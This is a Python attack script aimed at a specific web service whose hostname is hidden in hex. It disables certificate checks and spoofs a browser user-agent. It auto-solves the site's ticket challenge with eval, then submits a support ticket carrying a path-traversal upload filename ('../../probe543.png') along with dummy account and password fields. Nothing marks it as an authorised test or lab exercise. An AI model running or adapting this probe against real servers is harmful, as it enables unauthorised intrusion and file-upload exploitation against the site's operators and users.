import urllib.request, urllib.error, ssl, json, re

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

HOST = bytes.fromhex('726963686775796f6e652e636f6d').decode()
BASE = 'https://' + HOST

def req(url, method='GET', data=None, headers=None, timeout=40):
    h = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36',
         'Accept': 'application/json,text/plain,*/*'}
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except Exception as e:
        return -1, {}, repr(e).encode()

out = []
def log(*a):
    out.append(' '.join(str(x) for x in a))
    print(*a, flush=True)

st, h, b = req(BASE + '/api/status')
log('STATUS', st, b[:200].decode('utf-8', 'replace'))

st = -1
for i in range(3):
    st, h, b = req(BASE + '/api/tickets/public?action=challenge')
    log('CHALLENGE', i, st, b[:400].decode('utf-8', 'replace').replace('\n', ' '))
    if st == 200:
        break

ch = None
try:
    ch = json.loads(b.decode('utf-8', 'replace'))
except Exception:
    pass

if ch and ch.get('challenge'):
    q = ch['challenge'].get('question', '')
    tok = ch['challenge'].get('token', '')
    ans = ''
    try:
        expr = q.replace('x', '*').replace('X', '*').replace('=', '').replace('?', '').strip()
        expr = re.sub(r'[^0-9+\-*/() ]', '', expr)
        ans = str(int(eval(expr)))
    except Exception as e:
        log('evalerr', repr(e))
    log('Q', q, 'ANS', ans, 'TOK', tok)

    boundary = '----wl5430101'
    def part(k, v):
        return ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, k, v)).encode()
    body = b''
    fields = {'action': 'create', 'website': '', 'challengeToken': tok, 'challengeAnswer': ans,
              'verifyMethod': 'password_history', 'category': 'other', 'priority': 'normal',
              'guestAccountRef': 'test', 'guestHistoricalPassword': 'test', 'guestAgentRef': '',
              'guestContact': '', 'relatedTaskName': '', 'relatedChannelRef': '',
              'title': 'probe', 'body': 'probe'}
    for k, v in fields.items():
        body += part(k, v)
    body += ('--%s\r\nContent-Disposition: form-data; name="files"; filename="../../probe543.png"\r\nContent-Type: image/png\r\n\r\n' % boundary).encode()
    body += b'\x89PNG\r\n\x1a\n' + b'\x00' * 16 + ('\r\n--%s--\r\n' % boundary).encode()
    st, h, b = req(BASE + '/api/tickets/public', method='POST', data=body,
                   headers={'Content-Type': 'multipart/form-data; boundary=' + boundary,
                            'Origin': BASE, 'Referer': BASE + '/tickets'})
    log('CREATE', st, b[:600].decode('utf-8', 'replace'))

log('DONE')
open('wl5430101_out.txt', 'w').write('\n'.join(out))
